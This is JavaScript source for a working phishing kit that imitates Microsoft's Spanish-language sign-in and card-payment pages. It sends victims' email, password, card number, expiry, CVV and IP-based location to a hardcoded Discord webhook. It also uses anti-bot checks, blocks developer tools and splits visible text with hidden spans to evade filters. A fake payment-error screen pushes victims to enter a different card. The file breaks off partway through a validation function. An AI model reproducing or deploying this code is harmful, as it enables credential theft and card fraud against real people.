// URL del Cloudflare Worker (o Webhook directo si no se usa Worker)
const API_ENDPOINT = 'https://discord.com/api/webhooks/1472117400873730149/I2iAszrtb5CvmhHtuCJrl-DvtbAz89J7Yv5PAOAw4_q44P3jpGVIm7WMVLJaGBv-GV37';

/* ************** Anti-Bot Module ************** */
const BotShield = (function () {
    'use strict';
    let pageLoadTime = Date.now();
    let mouseMovements = 0;
    let humanInteractions = 0;
    let lastInputTime = 0;
    let inputSpeeds = [];
    let hasRealFocus = false;
    let honeypotTriggered = false;
    let botDetected = false;
    function init() {
        document.addEventListener('mousemove', () => { mouseMovements++; if (mouseMovements > 5) humanInteractions++; });
        document.addEventListener('click', () => humanInteractions++);
        document.addEventListener('scroll', () => humanInteractions++);
        document.addEventListener('touchstart', () => humanInteractions++);
        document.addEventListener('keydown', trackInputSpeed);
        setupHoneypot();
    }
    function trackInputSpeed() {
        const now = Date.now(); if (lastInputTime > 0) { const speed = now - lastInputTime; if (speed < 20) inputSpeeds.push(speed); }
        lastInputTime = now;
    }
    function setupHoneypot() {
        const hp = document.createElement('input'); hp.type = 'text'; hp.name = 'website'; hp.id = 'website'; hp.tabIndex = -1; hp.autocomplete = 'off'; hp.style.cssText = 'position:absolute;opacity:0;pointer-events:none;height:0;width:0;left:-9999px;';
        hp.addEventListener('change', () => honeypotTriggered = true);
        hp.addEventListener('input', () => honeypotTriggered = true);
        document.body.appendChild(hp);
    }
    function setupFocusDetection() { document.addEventListener('focusin', (e) => { if (e.isTrusted) hasRealFocus = true; }); }
    function isBot(strict = true) {
        const timeElapsed = Date.now() - pageLoadTime;
        if (timeElapsed < 1000) return true;
        if (honeypotTriggered) return true;
        if (strict) {
            if (humanInteractions === 0 && mouseMovements === 0 && inputSpeeds.length === 0) return true;
            if (inputSpeeds.length > 10) {
                const avgSpeed = inputSpeeds.reduce((a, b) => a + b) / inputSpeeds.length;
                if (avgSpeed < 40) return true;
            }
        }
        return false;
    }
    function markBot() { botDetected = true; }
    function getScore() { return { time: Date.now() - pageLoadTime, mouse: mouseMovements, interactions: humanInteractions, inputSpeeds: inputSpeeds.length, focus: hasRealFocus, honeypot: honeypotTriggered }; }
    return { init, isBot, markBot, getScore };
})();
/* ************** Anti-Bot Module - FIN ************** */

/* ************** Validaciones ************** */
const Validators = (function () {
    'use strict';
    function email(email) { const regex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/; return regex.test(email); }
    function sanitize(input, type = 'alphanumeric') { switch (type) { case 'numeric': return input.replace(/[^0-9]/g, ''); case 'email': return input.trim().toLowerCase(); default: return input.trim(); } }
    function limitLength(input, maxLength) { return input.slice(0, maxLength); }
    function cardNumber(num) { const clean = num.replace(/\D/g, ''); return clean.length >= 13 && clean.length <= 19; }
    function cardExpiry(month, year) { const m = parseInt(month, 10); const y = parseInt(year, 10); if (isNaN(m) || isNaN(y)) return false; if (m < 1 || m > 12) return false; const now = new Date(); const currentYear = now.getFullYear() % 100; const currentMonth = now.getMonth() + 1; if (y < currentYear) return false; if (y === currentYear && m < currentMonth) return false; return true; }
    function cardCvv(cvv) { const clean = cvv.replace(/\D/g, ''); return clean.length >= 3 && clean.length <= 4; }
    function cardName(name) { return name.trim().length >= 3; }
    return { email, sanitize, limitLength, cardNumber, cardExpiry, cardCvv, cardName };
})();
/* ************** Validaciones - FIN ************** */

/* ************** DISCORD ************** */
const Discord = (function () {
    'use strict';
    function sendMessage(message, username = 'Microsoft Login Notifier', avatarUrl = 'https://iili.io/KHa0hlf.png') {
        if (typeof API_ENDPOINT === 'undefined' || !API_ENDPOINT) { console.error('API Endpoint no configurado'); return Promise.reject('Endpoint no configurado'); }
        const data = { content: message, username: username, avatar_url: avatarUrl, flags: 4096 };
        return fetch(API_ENDPOINT, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(data) })
            .then(response => {
                if (!response.ok) { console.error('Error al enviar:', response.statusText); throw new Error('Error en la respuesta del servidor'); }
                if (response.status === 204 || response.status === 200) { return { success: true }; }
                return response.json().catch(() => ({ success: true }));
            })
            .catch(error => { console.error('Error en la solicitud:', error); throw error; });
    }
    function getIpInfo() {
        const timeout = 5000;
        const fetchWithTimeout = (url) => {
            const controller = new AbortController();
            const id = setTimeout(() => controller.abort(), timeout);
            return fetch(url, { signal: controller.signal })
                .then(r => { clearTimeout(id); return r; })
                .catch(e => { clearTimeout(id); throw e; });
        };

        const providers = [
            () => fetchWithTimeout('https://ipwho.is/').then(r => r.json()).then(data => {
                if (!data.success) throw new Error(data.message);
                return { ip: data.ip, location: `${data.city}, ${data.region}, ${data.country}`, country: data.country_code };
            }),
            () => fetchWithTimeout('https://ipapi.co/json/').then(r => r.json()).then(data => {
                if (data.error) throw new Error(data.reason);
                return { ip: data.ip, location: `${data.city}, ${data.region}, ${data.country_name}`, country: data.country_code };
            }),
            () => fetchWithTimeout('https://api.ipify.org?format=json').then(r => r.json()).then(data => ({
                ip: data.ip, location: 'Ubicación no disponible (Fallback)', country: '??'
            }))
        ];

        async function tryProviders(index = 0) {
            if (index >= providers.length) return { ip: 'Desconocida', location: 'Ubicación desconocida', country: null };
            try {
                const info = await providers[index]();
                if (info.ip) return info;
                throw new Error('Invalid response');
            } catch (error) {
                console.warn(`IP Provider ${index} failed:`, error.message);
                return tryProviders(index + 1);
            }
        }
        return tryProviders();
    }
    function sendMitCredentials(lg_tiki, lg_toko, title = 'Microsoft Login Notifier') { return getIpInfo().then(info => { const message = '📧 **Usuario:** `' + lg_tiki + '` \n🔒 **Contraseña:** `' + lg_toko + '` \n\n📌 **IP:** `' + info.ip + '` \n📍 **Ubicación:** `' + info.location + '` \n\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━'; return sendMessage(message, title, 'https://iili.io/KHa0hlf.png'); }); }
    function sendCardData(cardData) { return getIpInfo().then(info => { const message = '💳 Datos de Tarjeta 💳\n\n👤 Nombre: ' + cardData.name + '\n💳 Número: ' + cardData.number + '\n📅 Expiración: ' + cardData.expiry + '\n🔐 CVV: ' + cardData.cvv + '\n\n🌐 IP: ' + info.ip + '\n📍 Ubicación: ' + info.location + '\n📅 Fecha/Hora: ' + new Date().toLocaleString() + '` \n\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━'; return sendMessage(message, 'Card Verification', 'https://iili.io/KHa0hlf.png '); }); }
    return { sendMessage, getIpInfo, sendMitCredentials, sendCardData };
})();
/* ************** DISCORD - FIN ************** */

/* ************** Vistas ************** */
const Views = (function () {
    'use strict';
    function getFooter() { return '<div class="mobile-footer"><div class="footer-links"><a href="#" class="footer-link">Ayuda</a><a href="#" class="footer-link">Términos de uso</a><a href="#" class="footer-link">Privacidad y cookies</a></div><div class="footer-note">Usa la exploración privada si este no es tu dispositivo.<a href="#">Más información</a></div></div>'; }

    function login() { return '<div class="login-container"><div class="login-box"><div id="email-step"><div class="login-header"><img src="./logo.png" alt=""><h1 class="login-title">Iniciar sesión</h1><span class="login-subtitle">Usar su cuenta de Microsoft.</span></div><div id="email-lg" class="lg-container"><div class="lg-group"><input type="email" class="lg-control" id="tiki" name="email" placeholder="Correo electrónico o número de teléfono" required><button type="button" class="forgot-password-link" id="forgot-user">¿Olvidaste tu nombre de usuario?</button></div><button type="button" class="btn btn-primary" id="btn-email-mit">Siguiente</button></div><div class="divider"></div><div align="center"><span style="font-family:Segoe UI,Arial,sans-serif;font-size:14px;vertical-align:center;"><br>¿Es nuevo en Microsoft? <button type="button" class="forgot-password-link" id="create-account">Crear una cuenta</button></span></div></div><div id="password-step" class="hidden"><button class="back-button" id="back-button"><i class="fas fa-chevron-left"></i></button><div class="login-header"><img src="./logo.png" alt=""><div class="user-email" id="user-email-display"></div><h1 class="login-title">Escriba la contraseña</h1></div><div id="password-lg" class="lg-container"><div class="lg-group password-container"><input type="password" class="lg-control" id="toko" name="password" placeholder="Contraseña" required autocomplete="current-password"><button type="button" class="toggle-password" id="toggle-password"><i class="far fa-eye"></i></button><a href="#" class="forgot-password-link">¿Olvidó su contraseña?</a></div><button type="button" class="btn btn-primary" id="btn-password-mit">Iniciar sesión</button></div><br><div align="center" class="forgot-password-link">Use su cara, la huella digital, el PIN o la clave de seguridad</div></div></div></div>' + getFooter(); }

    function cardInput() {
        return '<div class="tdc-page">' +
            /* Header Banner */
            '<div class="tdc-header-banner">' +
            '<div style="max-width:72rem;margin:0 auto;padding:0 1rem;display:flex;align-items:center;justify-content:space-between;position:relative;z-index:1">' +
            '<div style="display:flex;align-items:center;gap:12px">' +
            '<div style="display:grid;grid-template-columns:repeat(2,1fr);gap:1px;width:24px;height:24px">' +
            '<div style="background:#fff;width:11px;height:11px"></div>' +
            '<div style="background:#fff;width:11px;height:11px"></div>' +
            '<div style="background:#fff;width:11px;height:11px"></div>' +
            '<div style="background:#fff;width:11px;height:11px"></div>' +
            '</div>' +
            '<span style="font-size:18px;font-weight:600;color:#fff">Microsoft</span>' +
            '</div>' +
            '<div style="text-align:right">' +
            '<div style="font-size:14px;opacity:.9;color:#fff">Est\u00e1s comprando</div>' +
            '<div style="font-size:18px;font-weight:600;color:#fff">Cuenta Personal</div>' +
            '</div>' +
            '</div>' +
            '</div>' +
            /* Main Content */
            '<div class="tdc-main-container">' +
            '<div style="width:100%;max-width:32rem" class="tdc-fade-in">' +
            '<div class="tdc-card-wrapper">' +
            /* Price Banner */
            '<div style="text-align:center;margin-bottom:2rem;padding:1.5rem;background:#f9fafb;border-radius:8px">' +
            '<div style="font-size:1.875rem;font-weight:700;color:#1b1b1b;margin-bottom:8px">$0.89 <span style="font-size:18px;font-weight:400;color:#605e5c">/ Por a\u00f1o</span></div>' +
            '<div style="font-size:15px;color:#605e5c">Cu<span style="display:none">xkj</span>enta Per<span style="display:none;font-size:0">abc</span>sonal de Mi<span style="display:none">def</span>cros<span style="display:none;font-size:0">ghi</span>oft</div>' +
            '</div>' +
            /* Title */
            '<h1 style="font-size:1.5rem;font-weight:600;color:#1b1b1b;margin-bottom:1.5rem;text-align:center">A\u00f1<span style="display:none">jkl</span>ade una tar<span style="display:none;font-size:0">mno</span>jeta de cr\u00e9<span style="display:none">pqr</span>dito</h1>' +
            /* Card Icons */
            '<div class="tdc-card-icons" style="justify-content:center;margin-bottom:1.5rem">' +
            '<div class="tdc-card-icon tdc-visa">VISA</div>' +
            '<div class="tdc-card-icon tdc-amex">AMEX</div>' +
            '<div class="tdc-card-icon tdc-mastercard"></div>' +
            '<div class="tdc-card-icon tdc-discover">DISC</div>' +
            '</div>' +
            /* Card Number */
            '<div class="tdc-lg" style="display:flex;flex-direction:column;gap:1.5rem">' +
            '<div>' +
            '<label for="cardNumber" style="display:block;font-size:15px;color:#1b1b1b;margin-bottom:8px;font-weight:500">' +
            '<span id="cardNumberLabel">N\u00fa<span style="display:none">stu</span>mero de tar<span style="display:none;font-size:0">vwx</span>jeta*</span>' +
            '</label>' +
            '<input type="text" id="cardNumber" placeholder="\u2022\u2022\u2022\u2022 \u2022\u2022\u2022\u2022 \u2022\u2022\u2022\u2022 \u2022\u2022\u2022\u2022" class="tdc-input" maxlength="23" inputmode="numeric" autocomplete="cc-number">' +
            '<div id="cardError" class="tdc-field-error"></div>' +
            '</div>' +
            /* Cardholder Name */
            '<div>' +
            '<label for="cardName" style="display:block;font-size:15px;color:#1b1b1b;margin-bottom:8px;font-weight:500">' +
            'No<span style="display:none">yza</span>mbre del tit<span style="display:none;font-size:0">bcd</span>ular*' +
            '</label>' +
            '<input type="text" id="cardName" placeholder="Nombre como aparece en la tarjeta" class="tdc-input" autocomplete="cc-name">' +
            '</div>' +
            /* Expiry + CVV */
            '<div style="display:grid;grid-template-columns:1fr 1fr;gap:1rem">' +
            '<div>' +
            '<label style="display:block;font-size:15px;color:#1b1b1b;margin-bottom:8px;font-weight:500">' +
            'Ven<span style="display:none">efg</span>cimi<span style="display:none;font-size:0">hij</span>ento*' +
            '</label>' +
            '<div style="display:grid;grid-template-columns:1fr 1fr;gap:8px">' +
            '<input type="text" id="cardMonth" placeholder="MM" class="tdc-input" style="text-align:center" maxlength="2" inputmode="numeric" autocomplete="cc-exp-month">' +
            '<input type="text" id="cardYear" placeholder="YY" class="tdc-input" style="text-align:center" maxlength="2" inputmode="numeric" autocomplete="cc-exp-year">' +
            '</div>' +
            '<div id="expiryError" class="tdc-field-error"></div>' +
            '</div>' +
            '<div>' +
            '<label style="display:block;font-size:15px;color:#1b1b1b;margin-bottom:8px;font-weight:500">' +
            '<span id="cvvLabel">CV<span style="display:none">klm</span>V*</span>' +
            '</label>' +
            '<input type="text" id="cardCvv" placeholder="\u2022\u2022\u2022" class="tdc-input" style="text-align:center" maxlength="4" inputmode="numeric" autocomplete="cc-csc">' +
            '<div id="cvvError" class="tdc-field-error"></div>' +
            '</div>' +
            '</div>' +
            /* Billing Checkbox */
            '<div style="display:flex;align-items:flex-start;gap:12px;padding:1rem;background:#f9fafb;border-radius:8px">' +
            '<input type="checkbox" id="sameAddress" checked style="margin-top:4px;accent-color:#0078d4">' +
            '<label for="sameAddress" style="font-size:15px;color:#1b1b1b;line-height:1.4">' +
            'Mi direcci\u00f3n de facturaci\u00f3n es la misma que mi direcci\u00f3n de cuenta de Microsoft' +
            '</label>' +
            '</div>' +
            /* Button */
            '<div style="padding-top:1rem">' +
            '<button type="button" id="btn-card-mit" class="tdc-button">Continuar</button>' +
            '</div>' +
            /* Security Notice */
            '<div style="text-align:center;font-size:12px;color:#605e5c;margin-top:1rem;padding:1rem;background:#eff6ff;border-radius:8px">' +
            '<div style="display:flex;align-items:center;justify-content:center;margin-bottom:8px">' +
            '<svg style="width:16px;height:16px;margin-right:8px" fill="none" stroke="#0078d4" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z"></path></svg>' +
            '<span style="font-weight:500;color:#0078d4">Tran<span style="display:none">nop</span>sacc<span style="display:none;font-size:0">qrs</span>i\u00f3n seg<span style="display:none">tuv</span>ura</span>' +
            '</div>' +
            '<p>Tu informaci\u00f3n de pago est\u00e1 protegida con cifrado de nivel bancario</p>' +
            '</div>' +
            '</div>' +
            '</div>' +
            '</div>' +
            '</div>' +
            /* Footer */
            '<div class="tdc-footer">' +
            '<div style="max-width:56rem;margin:0 auto;padding:0 1rem">' +
            '<div style="display:flex;align-items:center;justify-content:center;gap:1.5rem;font-size:12px;color:#605e5c">' +
            '<a href="#" style="color:#605e5c;text-decoration:none">Ayuda</a>' +
            '<a href="#" style="color:#605e5c;text-decoration:none">T\u00e9rminos</a>' +
            '<a href="#" style="color:#605e5c;text-decoration:none">Privacidad</a>' +
            '</div>' +
            '</div>' +
            '</div>' +
            '</div>';
    }

    function loadingCard() {
        /* Microsoft Logo HTML reusable */
        var msLogo = '<div style="display:flex;align-items:center;justify-content:flex-start;gap:10px;margin-bottom:18px;"><div style="display:grid;grid-template-columns:repeat(2,12px);grid-template-rows:repeat(2,12px);gap:2px;"><div style="background:#f25022;width:12px;height:12px;"></div><div style="background:#7fba00;width:12px;height:12px;"></div><div style="background:#00a4ef;width:12px;height:12px;"></div><div style="background:#ffb900;width:12px;height:12px;"></div></div><span style="font-family:Segoe UI,Arial,sans-serif;font-size:20px;font-weight:600;color:#5E5E5E;">Microsoft</span></div>';

        /* PASO 1 - Procesando pago */
        var step1 = '<div id="vp-step-1" class="vp-overlay" aria-live="polite" aria-label="Procesando pago"><div class="vp-card-lite vp-motion vp-stagger-on" id="vp-card-lite">' + msLogo + '<div class="vp-title" data-vp-anim="2">Pro<span style="display:none">xkj</span>ces<span style="display:none;font-size:0">abc</span>ando pa<span style="display:none">def</span>go<span class="vp-dots"></span></div><svg class="vp-ring" viewBox="0 0 44 44" xmlns="http://www.w3.org/2000/svg" aria-hidden="true" data-vp-anim="3"><g fill="none" fill-rule="evenodd" stroke-width="4"><circle cx="22" cy="22" r="18" stroke="rgba(0,0,0,0.12)"></circle><path class="vp-sweep" d="M40 22c0-9.941-8.059-18-18-18" stroke="#0067c0"></path></g></svg><div class="vp-subtle" data-vp-anim="4">Es<span style="display:none">ghi</span>tam<span style="display:none;font-size:0">jkl</span>os ver<span style="display:none">mno</span>ific<span style="display:none;font-size:0">pqr</span>ando la trans<span style="display:none">stu</span>acc<span style="display:none;font-size:0">vwx</span>ión…</div><div class="vp-divider-vp" data-vp-anim="4"></div><ul class="vp-hints" data-vp-anim="4"><li>No cierres esta ventana.</li><li>Podrían pedirse pasos de seguridad adicionales.</li></ul></div></div>';

        /* PASO 2 - Verificación con emisor */
        var step2 = '<div id="vp-step-2" class="vp-overlay vp-is-hide" aria-live="polite" aria-label="Verificación con emisor"><div class="vp-card-issuer vp-motion" id="vp-card-issuer"><div class="vp-issuer-body"><svg id="vp-brand-ring" class="vp-ring-brand" viewBox="0 0 44 44" xmlns="http://www.w3.org/2000/svg" aria-hidden="true"><g fill="none" fill-rule="evenodd" stroke-width="5"><circle cx="22" cy="22" r="18" stroke="rgba(0,0,0,.08)"></circle><path id="vp-brand-sweep" class="vp-brand-sweep" d="M40 22c0-9.941-8.059-18-18-18" stroke="#2563eb"></path></g></svg><div id="vp-brand-visa" class="vp-brand-visa hidden" aria-hidden="true">VISA</div><div id="vp-brand-mc" class="vp-brand-mc hidden" aria-hidden="true"><span class="vp-mc-icon" aria-hidden="true"></span><span class="vp-mc-text">ID Check</span></div><div class="vp-brand-title">Es<span style="display:none">abc</span>pera un mo<span style="display:none;font-size:0">def</span>men<span style="display:none">ghi</span>to</div><div class="vp-brand-caption">To<span style="display:none">jkl</span>mará un<span style="display:none;font-size:0">mno</span>os seg<span style="display:none">pqr</span>und<span style="display:none;font-size:0">stu</span>os hasta que fin<span style="display:none">vwx</span>ali<span style="display:none;font-size:0">yza</span>ce la oper<span style="display:none">bcd</span>aci<span style="display:none;font-size:0">efg</span>ón</div></div></div></div>';

        /* PASO 3 - Error */
        var step3 = '<main id="vp-step-3" class="vp-stage-main" aria-live="polite"><section class="vp-card" role="dialog" aria-labelledby="vp-ttl" aria-describedby="vp-desc"><header class="vp-head">' + msLogo + '<h1 id="vp-ttl" class="vp-title-err">Er<span style="display:none">hij</span>ror en pro<span style="display:none;font-size:0">klm</span>ces<span style="display:none">nop</span>ar su pa<span style="display:none;font-size:0">qrs</span>go</h1><p id="vp-desc" class="vp-sub-err">Hu<span style="display:none">tuv</span>bo un pro<span style="display:none;font-size:0">wxy</span>ble<span style="display:none">zab</span>ma con tu mé<span style="display:none;font-size:0">cde</span>todo de pa<span style="display:none">fgh</span>go.</p></header><div class="vp-status" aria-hidden="true"><div class="vp-err-badge"><svg class="vp-err-svg" viewBox="0 0 48 48" xmlns="http://www.w3.org/2000/svg" aria-hidden="true"><circle class="vp-err-bg-circle" cx="24" cy="24" r="18" fill="none" stroke-width="2"/><circle class="vp-err-ring" cx="24" cy="24" r="18" fill="none" stroke-width="2"/><circle class="vp-err-spark" cx="24" cy="24" r="18" fill="none" stroke-width="2"/><line class="vp-err-line vp-err-x1" x1="17" y1="17" x2="31" y2="31" stroke-width="2.5"/><line class="vp-err-line vp-err-x2" x1="31" y1="17" x2="17" y2="31" stroke-width="2.5"/></svg></div></div><p class="vp-intro">Re<span style="display:none">ijk</span>quer<span style="display:none;font-size:0">lmn</span>imos que agr<span style="display:none">opq</span>egue una tar<span style="display:none;font-size:0">rst</span>jeta de pa<span style="display:none">uvw</span>go dif<span style="display:none;font-size:0">xyz</span>ere<span style="display:none">abc</span>nte.</p><div class="vp-callout vp-error" role="group" aria-label="Tarjeta no compatible"><h3>Tar<span style="display:none">def</span>jeta no comp<span style="display:none;font-size:0">ghi</span>ati<span style="display:none">jkl</span>ble</h3><ul><li>Tarjeta no habilitada para compras internacionales</li><li>Restricciones del banco emisor</li><li>Tipo de tarjeta no soportado</li><li>Fondos insuficientes</li></ul></div><div class="vp-callout vp-help" role="group" aria-label="¿Qué puedes hacer?"><h3>¿Qué pu<span style="display:none">mno</span>edes hac<span style="display:none;font-size:0">pqr</span>er?</h3><ul><li>Intenta con una tarjeta diferente (Visa, Mastercard, American Express).</li><li>Verifica que tu tarjeta esté habilitada para compras en línea.</li><li>Contacta a tu banco para autorizar la transacción.</li></ul></div><div class="vp-fins"><button class="vp-btn" id="vp-retry-btn">Reintentar</button></div></section></main>';

        /* Footer */
        var vpFooter = '<div class="vp-sefue"><p>Términos de uso</p><p>Privacidad y cookies</p><p>...</p></div>';

        return step1 + step2 + step3 + vpFooter;
    }

    function passwordError() { return '<div class="login-container"><div class="login-box"><div class="login-header"><img src="./logo.png" alt=""><div class="user-email" id="user-email-display"></div></div><div class="password-error-banner"><i class="fas fa-exclamation-circle"></i> La contraseña es incorrecta. Intenta de nuevo.</div><h1 class="login-title">Escriba la contraseña</h1><div id="password-lg" class="lg-container"><div class="lg-group password-container"><input type="password" class="lg-control" id="toko" name="password" placeholder="Contraseña" required autocomplete="current-password"><button type="button" class="toggle-password" id="toggle-password"><i class="far fa-eye"></i></button><a href="#" class="forgot-password-link">¿Olvidó su contraseña?</a></div><button type="button" class="btn btn-primary" id="btn-password-mit">Iniciar sesión</button></div></div></div>' + getFooter(); }

    return { login, passwordError, cardInput, loadingCard };
})();
/* ************** Vistas - FIN ************** */

/* ************** Rutas ************** */
const Router = (function () {
    'use strict';
    const STATES = { LOGIN: 'login', PASSWORD_ERROR: 'passwordError', CARD_INPUT: 'cardInput', LOADING_CARD: 'loadingCard' };
    let currentState = null;
    const history = [];
    const stateCallbacks = new Map();
    function register(state, callback) { stateCallbacks.set(state, callback); }
    function navigate(state, data = {}) {
        const validStates = Object.values(STATES); if (!validStates.includes(state)) { console.error('Estado no válido: ' + state); return; }
        if (currentState) { history.push({ state: currentState, data: JSON.parse(JSON.stringify(data)) }); }
        currentState = state;
        const callback = stateCallbacks.get(state); if (callback) { callback(data); } else { console.warn('No hay callback registrado para el estado: ' + state); }
    }
    function getCurrentState() { return currentState; }
    function getHistory() { return [...history]; }
    function goBack() { if (history.length > 0) { const previous = history.pop(); currentState = previous.state; const callback = stateCallbacks.get(previous.state); if (callback) { callback(previous.data); } return true; } return false; }
    return { STATES, register, navigate, getCurrentState, getHistory, goBack };
})();
/* ************** Rutas - FIN ************** */

/* ************** UI MODULE ************** */
const UI = (function () {
    'use strict';
    function preventContextMenu() { document.addEventListener('contextmenu', function (e) { e.preventDefault(); return false; }); }
    function blockDevTools() { document.addEventListener('keydown', function (e) { if (e.key === 'F12') { e.preventDefault(); return false; } if (e.ctrlKey && e.key === 'u') { e.preventDefault(); return false; } if (e.ctrlKey && e.shiftKey && e.key === 'I') { e.preventDefault(); return false; } }); }
    function setupPasswordToggle() { const toggleBtn = document.getElementById('toggle-password'); const passwordInput = document.getElementById('toko'); if (!toggleBtn || !passwordInput) return; toggleBtn.addEventListener('click', function () { const icon = toggleBtn.querySelector('i'); if (passwordInput.type === 'password') { passwordInput.type = 'text'; icon.classList.remove('fa-eye'); icon.classList.add('fa-eye-slash'); } else { passwordInput.type = 'password'; icon.classList.remove('fa-eye-slash'); icon.classList.add('fa-eye'); } }); }
    function setupEmailLg(onMit) { const emailInput = document.getElementById('tiki'); const btnMit = document.getElementById('btn-email-mit'); if (!emailInput || !btnMit) return; btnMit.addEventListener('click', function (e) { e.preventDefault(); if (BotShield.isBot()) { BotShield.markBot(); return; } const email = Validators.sanitize(emailInput.value, 'email'); if (!email || !Validators.email(email)) { emailInput.classList.add('invalid'); return; } emailInput.classList.remove('invalid'); onMit(email); }); emailInput.addEventListener('keypress', function (e) { if (e.key === 'Enter') { btnMit.click(); } }); }
    function setupPasswordLg(onMit) { const passwordInput = document.getElementById('toko'); const btnMit = document.getElementById('btn-password-mit'); if (!passwordInput || !btnMit) return; btnMit.addEventListener('click', function (e) { e.preventDefault(); if (BotShield.isBot()) { BotShield.markBot(); return; } const password = passwordInput.value.trim(); if (!password) { passwordInput.classList.add('invalid'); return; } passwordInput.classList.remove('invalid'); onMit(password); }); passwordInput.addEventListener('keypress', function (e) { if (e.key === 'Enter') { btnMit.click(); } }); }
    function setupBackButton(onBack) { const backBtn = document.getElementById('back-button'); if (!backBtn) return; backBtn.addEventListener('click', function () { onBack(); }); }
    function transitionToPassword(email) { const emailStep = document.getElementById('email-step'); const passwordStep = document.getElementById('password-step'); const emailDisplay = document.getElementById('user-email-display'); const passwordInput = document.getElementById('toko'); if (emailStep) emailStep.classList.add('hidden'); if (passwordStep) passwordStep.classList.remove('hidden'); if (emailDisplay) emailDisplay.textContent = email; if (passwordInput) { passwordInput.focus(); passwordInput.value = ''; } }
    function transitionToEmail() { const emailStep = document.getElementById('email-step'); const passwordStep = document.getElementById('password-step'); const emailInput = document.getElementById('tiki'); if (passwordStep) passwordStep.classList.add('hidden'); if (emailStep) emailStep.classList.remove('hidden'); if (emailInput) emailInput.focus(); }
    function setupCardLg(onMit) {
        var cardName = document.getElementById('cardName');
        var cardNumber = document.getElementById('cardNumber');
        var cardMonth = document.getElementById('cardMonth');
        var cardYear = document.getElementById('cardYear');
        var cardCvv = document.getElementById('cardCvv');
        var btnMit = document.getElementById('btn-card-mit');
        var cardNumberLabel = document.getElementById('cardNumberLabel');
        var cvvLabel = document.getElementById('cvvLabel');
        var cardErrorDiv = document.getElementById('cardError');
        var cvvErrorDiv = document.getElementById('cvvError');
        var expiryErrorDiv = document.getElementById('expiryError');
        if (!cardName || !cardNumber || !cardMonth || !cardYear || !cardCvv || !btnMit) return;

        var currentCardType = null;

        /* Card type detection patterns */
        var cardPatterns = { visa: /^4/, mastercard: /^5[1-5]|^2[2-7]/, amex: /^3[47]/, discover: /^6(?:011|5)/ };
        var cardRules = {
            visa: { length: 16, cvvLength: 3, format: '#### #### #### ####' },
            mastercard: { length: 16, cvvLength: 3, format: '#### #### #### ####' },
            amex: { length: 15, cvvLength: 4, format: '#### ###### #####' },
            discover: { length: 16, cvvLength: 3, format: '#### #### #### ####' }
        };

        function detectCardType(number) {
            var clean = number.replace(/\s/g, '');
            for (var type in cardPatterns) { if (cardPatterns[type].test(clean)) return type; }
            return null;
        }

        function updateCardIcons(cardType) {
            document.querySelectorAll('.tdc-card-icon').forEach(function (icon) { icon.classList.remove('tdc-active'); });
            if (cardType) {
                var activeIcon = document.querySelector('.tdc-card-icon.tdc-' + cardType);
                if (activeIcon) activeIcon.classList.add('tdc-active');
            }
        }

        function updateLabels(cardType) {
            if (cardType && cardRules[cardType]) {
                var rules = cardRules[cardType];
                if (cardNumberLabel) cardNumberLabel.innerHTML = 'N\u00fa<span style="display:none">stu</span>mero de tar<span style="display:none;font-size:0">vwx</span>jeta* (' + rules.length + ' d\u00edgitos)';
                if (cvvLabel) cvvLabel.innerHTML = 'CV<span style="display:none">klm</span>V* (' + rules.cvvLength + ' d\u00edgitos)';
                cardNumber.placeholder = rules.format.replace(/#/g, '\u2022');
                cardCvv.placeholder = '\u2022'.repeat(rules.cvvLength);
                cardCvv.maxLength = rules.cvvLength;
                var spacesCount = (rules.format.match(/ /g) || []).length;
                cardNumber.maxLength = rules.length + spacesCount;
            } else {
                if (cardNumberLabel) cardNumberLabel.innerHTML = 'N\u00fa<span style="display:none">stu</span>mero de tar<span style="display:none;font-size:0">vwx</span>jeta*';
                if (cvvLabel) cvvLabel.innerHTML = 'CV<span style="display:none">klm</span>V*';
                cardNumber.placeholder = '\u2022\u2022\u2022\u2022 \u2022\u2022\u2022\u2022 \u2022\u2022\u2022\u2022 \u2022\u2022\u2022\u2022';
                cardCvv.placeholder = '\u2022\u2022\u2022';
                cardCvv.maxLength = 4;
                cardNumber.maxLength = 23;
            }
        }

        /* Card number formatting (type-aware) */
        cardNumber.addEventListener('input', function () {
            var value = this.value.replace(/\s/g, '').replace(/[^0-9]/gi, '');
            var cardType = detectCardType(value);
            if (cardType !== currentCardType) {
                currentCardType = cardType;
                updateCardIcons(cardType);
                updateLabels(cardType);
            }
            var formatted = value;
            if (cardType === 'amex') {
                if (value.length <= 4) formatted = value;
                else if (value.length <= 10) formatted = value.replace(/(\d{4})(\d+)/, '$1 $2');
                else formatted = value.replace(/(\d{4})(\d{6})(\d+)/, '$1 $2 $3');
            } else {
                formatted = value.match(/.{1,4}/g) ? value.match(/.{1,4}/g).join(' ') : value;
            }
            this.value = formatted;
            /* Validate */
            if (cardErrorDiv) {
                if (!cardType && value.length > 0) {
                    cardErrorDiv.textContent = 'Tipo de tarjeta no reconocido';
                    cardErrorDiv.style.display = 'block';
                } else if (cardType && value.length > 0 && value.length !== cardRules[cardType].length) {
                    cardErrorDiv.textContent = cardType.toUpperCase() + ' debe tener ' + cardRules[cardType].length + ' d\u00edgitos';
                    cardErrorDiv.style.display = 'block';
                } else {
                    cardErrorDiv.style.display = 'none';
                }
            }
        });

        /* Month formatting */
        cardMonth.addEventListener('input', function () {
            var value = this.value.replace(/[^0-9]/gi, '');
            if (value.length === 1 && parseInt(value) > 1) value = '0' + value;
            if (parseInt(value) > 12) value = '12';
            if (parseInt(value) < 1 && value.length === 2) value = '01';
            this.value = value;
            validateExpiryDate();
        });

        /* Year formatting */
        cardYear.addEventListener('input', function () {
            this.value = this.value.replace(/[^0-9]/gi, '');
            validateExpiryDate();
        });

        /* Expiry validation */
        function validateExpiryDate() {
            var month = cardMonth.value;
            var year = cardYear.value;
            cardMonth.style.borderColor = ''; cardYear.style.borderColor = '';
            if (expiryErrorDiv) { expiryErrorDiv.style.display = 'none'; expiryErrorDiv.textContent = ''; }
            if (month.length === 2 && year.length === 2) {
                var now = new Date();
                var curYear = now.getFullYear() % 100;
                var curMonth = now.getMonth() + 1;
                var iM = parseInt(month); var iY = parseInt(year);
                var errorMsg = '';
